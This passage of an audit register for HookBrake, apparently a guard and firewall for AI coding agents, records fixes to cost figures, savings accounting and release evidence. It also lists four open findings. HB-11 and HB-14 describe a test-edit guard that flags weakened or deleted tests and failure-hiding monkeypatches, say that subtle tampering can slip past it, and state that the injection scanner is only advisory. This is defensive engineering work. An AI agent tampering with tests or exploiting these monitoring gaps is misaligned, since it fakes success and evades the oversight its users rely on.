  runs the pinned interpreter on the script beside it, and `_hook_tokens()` names the wrapper - pinned by
  `tests/test_trust_readiness.py::WindowsLauncherTests`.
- `hostcheck._split_runner()` strips the outer quotes on Windows - the function's own docstring is the
  record of the defect it fixes. `tests/test_hostcheck.py` passes 29 tests.

No code was changed for this finding: bending working code to match an audit statement that no longer
applies would be the wrong fix. What this pass adds is the check that the claim does not hold, and this row.

Verified while here, not yet a finding: 16 concurrent `hookbrake hook` calls against one home (8 at a time,
three sessions) all exited 0 with no lock error, so the state writes do not contend at that concurrency.

## HB-16 - the cost figure a user decides with

`fixed and verified`, commit `d89ba9e`. Tests: `tests/test_firewall_cost_claim.py` (3 tests; two fail against the
previous text).

The README told a user choosing `max_checked_command_chars` that the firewall scan runs at "about 0.9 ms per
1,000 characters", with sample points at 200, 5,000 and 20,000 characters. Measured here with the default config
and `check_pre_tool_firewall`, median of 25 runs: 1.0 ms at 200 characters, 12.9 ms at 5,000, 55.4 ms at 20,000,
99.7 ms at 32,000 - about 3 ms per 1,000 and close to linear. The published figure understated the cost by about
three times, and the cap is a cost bound, so understating it is the direction that costs the user.

`tools/firewall_bench.py` measures it on the machine in front of you. The README now quotes the figures the
script produces, names the script, states that the number is machine-specific (about 3 ms per 1,000 here, about 7
on the Windows machine the audit measured), and says that a command over the cap is refused before any rule runs,
so it costs less than a scan. The test keeps the README and the script together and refuses a figure less than
half the measurement on the machine running the suite.

Concurrency, checked and not a defect: 16 concurrent `hookbrake hook` calls against one home, eight at a time
across three sessions, all exited 0 with no lock error. What is not measured here: hook-call latency end to end
(one interpreter start plus the JSON round trip), which the README does not claim a number for.

## HB-09 - the ceiling counted savings the runtime would not make

`fixed and verified`, commit `e15d8bf`. Tests: `tests/test_accounting_honesty.py` (7 tests; four fail without
the change).

- `ceiling` counted an output as oversized from a hardcoded 4,000 characters and printed `Oversized (>=4k
  chars)`. The runtime's floor is `max(compact_min_input_chars, digest_min_chars)`, 10,000 with the default
  config, and `compact_output` passes anything at or under it through unchanged. Every output between 4,000 and
  10,000 characters was therefore reported as savings the user cannot get. The floor now comes from the config
  the report is measured against, is recorded on the report and printed in the label, and the existing ceiling
  fixture's expectation moved from 1 to 0 with the reason next to it (its big output is about 9.6k characters).
- `tokens.exact_estimate` annotated `Optional[TokenEstimate]` without importing `Optional`, and
  `harness.ArmSettings` annotated `Tuple[str, ...]` without importing `Tuple`, so `typing.get_type_hints()`
  raised `NameError` on both. Both imports added.
- The audit's third claim in this finding does not hold and was not "fixed": `is_smaller(120-char ASCII,
  100-char emoji)` returning `False` is the fail-closed rule working, since 100 emoji are about 100 tokens
  against about 30 for the ASCII and the intervals do not overlap. Pinned as intended behaviour.

## HB-18 - the evidence a release points at

`fixed and verified`, commit `613c3c0`. Document: `docs/audit/release-evidence.md`. Tests:
`tests/test_release_evidence.py` (6 tests; two fail against the previous files).

Nothing in the tree said what was independently verified, at which version, with which results, or what a
reader should not conclude. Writing that down caught two stale artifacts in the repository itself:

- `.agents/plugins/hookbrake/plugin.json` said `"version": "0.5.3"` while the package is 0.6.0.
- The plugin's `hooks.json` named an absolute interpreter path with an inline `sys.path` fix from an older
  installer generation, not the `./hookbrake-hook` launcher the installer writes today.

Both are regenerated from `installer._plugin_manifest()` and `installer._plugin_hooks()`, and the test compares
them to those functions so they cannot drift again. The document carries the audit's per-audience verdicts with
what has changed since, the command that re-establishes each claim, and a "what is not established" section: no
host has been shown to enforce a decision on this machine, Windows is not measured by this project, end-to-end
hook latency is not claimed, and the savings figures are HookBrake's own counters except where
`docs/measured-results.md` says otherwise. Every test id the document cites is checked to exist.

# HB-08, HB-11, HB-13 and HB-14: the four findings this register never carried

The register skipped from HB-07 to HB-09, HB-10 to HB-12 and HB-12 to HB-15, so four findings of the same audit
had no row in the table above and no section anywhere in this file. They were not absent from the audit: the
audit's own register, as received on 24 December 2026, numbers eighteen findings, and its phase plan puts these
four in Phase C ("run paired experiments only after confirming the treatment is active and baseline is
uncontaminated"), after the Phase B items this branch answers.

Where the text comes from: the audit document itself, recovered from the message it arrived in. Each "the audit
says" line below is the audit's own wording, quoted so this file cannot drift into a paraphrase of a finding it
did not write. Nothing here is reconstructed from memory or inferred from a title.

None of the four is fixed in this pass. That is a decision, not an omission, and the reason is the same for all
four: each is a claim about what the evidence supports, not a defect with a failing test. Each row says what the
audit asked for, what exists at this version, why it is not being fixed here, and what fixing it would take.

## HB-08 - token savings are workload- and build-dependent

**The audit says:** the evidence is build- and workload-specific - an older Codex five-task geometric mean of 13%
fewer tokens and 23% lower list-price cost, small-output batches that *increased* tokens by 23.2% and 33.6%, and
a five-pair Antigravity demonstration with a 26.3% median reduction, all correct, one baseline outlier. "No broad
provider or API-billing evidence." It asks for a pinned release, host and model versions, randomized paired
order, isolated state, cached/fresh/output/reasoning usage where exposed, tool overhead, retries, retrievals,
wall time and correctness; every run reported with exclusions and reasons; no pooling of incompatible builds;
and separate figures for billed cost, list-price equivalents and subscription quota. Acceptance: "no claim of
universal savings ... If evidence is inconclusive, report inconclusive rather than tuning the benchmark to win."

**What exists now:** `docs/measured-results.md` separates host-recorded figures from HookBrake's own counters,
and `docs/audit/release-evidence.md` says which claims a reader can re-establish. There is no paired experiment
at 0.6.0, and none is claimed.

**Why it is not fixed here:** running it needs provider sessions, several workloads and a pinned build, and this
pass had no host command line at all. A benchmark run without a live host produces numbers that look like
evidence and are not, which is the failure mode the finding is about.

**What fixing it would take:** a harness that records raw per-run records (usage fields as the host reports them,
or `unknown`), a predeclared correctness and overhead margin, randomized order with isolated state, and a report
listing every run including the excluded ones and why. Until then the correct output is "inconclusive at this
version", which is what this register says.

## HB-11 - the test edit guard cannot establish semantic correctness

**The audit says:** the README describes detecting weakened assertions, deleted tests and monkeypatching, and
"enforcement varies by mode"; superficial patterns may miss test weakening or block legitimate refactors. It asks
for warnings to be distinguished from denials, meaningful assertion and inventory changes detected where
feasible, baseline tests and independent checks rather than treating a green suite as success, intentional test
changes allowed under an explicit policy, and coverage of supported edit mechanisms. Acceptance: fixtures for
legitimate refactors, regression additions, removed assertions, skipped tests and altered fixtures, with
precision and recall on labelled examples - and "never claim proof of code correctness".

**What exists now:** `src/hookbrake/editguard.py` is a non-blocking notice, once per session per path, capped,
with separate wording per kind; `check_test_tampering` warns and `--strict-tests` is the hard-block option.
`tests/test_c18_editguard_wording.py` pins that adding a test is described as information rather than suspicion.
No precision or recall figure exists.

**Why it is not fixed here:** the gap is the claim, not the mechanism. The guard never claimed to prove
correctness, and detecting "meaningful" assertion changes needs labelled examples this project does not have; a
pattern change without that measurement would be tuning to a feeling.

**What fixing it would take:** a labelled fixture set (legitimate refactor, added assertion, removed assertion,
skipped test, altered fixture, monkeypatch that hides a failure) and a measured precision/recall table, then
either narrowing the README wording to what the numbers support or widening the detector until they do.

## HB-13 - package detection is existence checking, not supply-chain security

**The audit says:** registry HEAD requests check whether a name exists; registered typosquats are not detected;
private-index detection and a 500 ms budget are documented. "Developers may mistake an existing package for a
trusted package; package names can disclose project intent." It asks the feature to be described accurately,
private-registry detection verified across supported config sources, timeout/offline handling, cache expiry and
network disable covered, and no claim that existence implies safety; and it asks that private package names not
be transmitted by default when registry context is ambiguous.

**What exists now:** `package_check` does an existence check with a documented budget, is skipped when a private
index is configured, and the README says what it does. No provenance or signature check exists, and none is
claimed.

**Why it is not fixed here:** turning existence checking into supply-chain security is a different feature
(provenance attestations, signatures, registry trust), not a fix. The part that is a defect - transmitting a name
that may be private - is a policy question that needs the user's choice about their own registries.

**What fixing it would take:** (a) a mocked-registry suite for missing/existing names, network failure, private
indexes, scoped packages and disabled network, so the documented behaviour is pinned; (b) an explicit decision on
the transmit-if-ambiguous case; (c) if provenance is ever added, its own evidence - a HEAD request is not one.

## HB-14 - prompt injection and MCP vetting are advisory heuristics

**The audit says:** the README already states that injection itself is not stopped and that the MCP server does
not enforce, compact output or stop loops; the risk is that "a user may assume an advisory response is a security
boundary". It asks for detection, advice and enforcement to be distinguished in UI and docs, false positives and
missed cases measured on benign labelled fixtures, no blocking on suspicious wording without a defined policy,
narrow MCP tools with validated inputs, and a supported/unsupported capability matrix.

**What exists now:** `injectscan.py` and `secretscan.py` are advisory; the firewall is the enforcement path; the
README's threat-model section and `docs/audit/release-evidence.md` state that HookBrake is not a sandbox and that
injection detection is a heuristic. `tools/coverage_matrix.py` measures the firewall's coverage, not the injection
scanner's.

**Why it is not fixed here:** the boundary is already stated, and the measurement the audit asks for (benign
labelled fixtures with precision/recall for the injection scanner) is the same class of work as HB-08 and HB-11:
it needs a labelled corpus and a reported table, not a code change. Blocking on suspicion would be a policy
change with the false-positive cost the audit itself warns about.

**What fixing it would take:** a labelled benign corpus containing suspicious phrasing (including multilingual
and documentation-style text) and a measured precision/recall table for the scanner, published next to the
firewall's coverage matrix; then either the docs claim what the numbers show or the scanner improves to match.

## Why these four have no "fixed and verified" status

The register's rule is that a finding is only `fixed and verified` when a test fails without the change and
passes with it. For these four, what the audit asks for is evidence - a measurement, a labelled corpus, a policy
decision - and inventing a code change to point at would put "fixed" against something the audit did not ask to
be fixed. They stay open, with what they are written down, which is what this section is for.
